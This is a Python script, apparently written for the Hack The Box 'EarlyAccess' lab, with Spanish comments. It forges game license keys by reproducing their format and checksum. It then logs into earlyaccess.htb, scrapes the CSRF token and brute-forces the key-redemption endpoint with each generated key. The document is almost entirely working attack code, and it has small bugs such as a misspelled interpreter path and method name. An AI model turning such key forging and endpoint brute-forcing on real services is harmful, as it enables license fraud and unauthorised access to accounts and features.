#!/urs/bin/python3

#keygen

from itertools import product
from pwn import *
import string, pdb, signal, sys, requests, urllib3, re

def def_handler(sig, frame):
    print("\n\n[!] Salinedo...\n")
    sys.exit(1)

#ctrl+C
signal.signal(signal.SIGINT,def_handler)

#calcular g3
def calc_g3():
    p1 = product(string.ascii_uppercase, repeat=2)
    p1 = [ "".join(i) for i in p1]
    
    uniques = {}
    
    for i in p1:
        for j in range(0,10):
            cadena = f"XP{i}{j}"
            value = sum(bytearray(cadena.encode()))
    
            uniques[value] = cadena

    return uniques.values()

#checksun
def calc_cs(key) -> int:
    gs = key.split('-')[:-1]
    return sum([sum(bytearray(g.encode())) for g in gs])

def keyGen():
    values = calc_g3()
    total_keys = []

    for key in values:
        key = f"KEY66-AYBZ0-{key}-GAMC6-"
        cs = calc_cs(key)

        final_key = key + str(cs)
        total_keys.append(final_key)
    return total_keys


def try_key(keys):

    login_url = "https://earlyaccess.htb/login"
    key_url = "https://earlyaccess.htb/key"
    key_add = "http://earlyaccess.htb/key/add"

    urllib3.disable_warnings()
    s = requests.session()
    s.verify = False

    r = s.get(login_url)

    token = re.findall(r'name="_token" value="(.*?)"', r.text)[0]

    data_post = {
            '_token': token,
            'email': 'test@gmail.com',
            'password': 'test1234' 
    }

    r = s.post(login_url, data=data_post)
    r = s.get(key_url)

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")

    time.sleep(2)

    counter = 1

    for key in keys:
        p1.status("probando con key %s [%s/60]" % (key, counter))
        token = re.findall(r'name="_token" value="(.*?)"', r.text)[0]
        post_data = {
                '_token': token,
                'key': key
        }
         
        r = s.post(key_add, data=post_data)

        if "Game-key is invalid" not in r.text:
             p1.succes("Tu key es valida" % key)
             sys.exit(0)
        time.sleep(2)
        counter += 1

if __name__ == '__main__':
   
    keys = keyGen()

    try_key(keys)
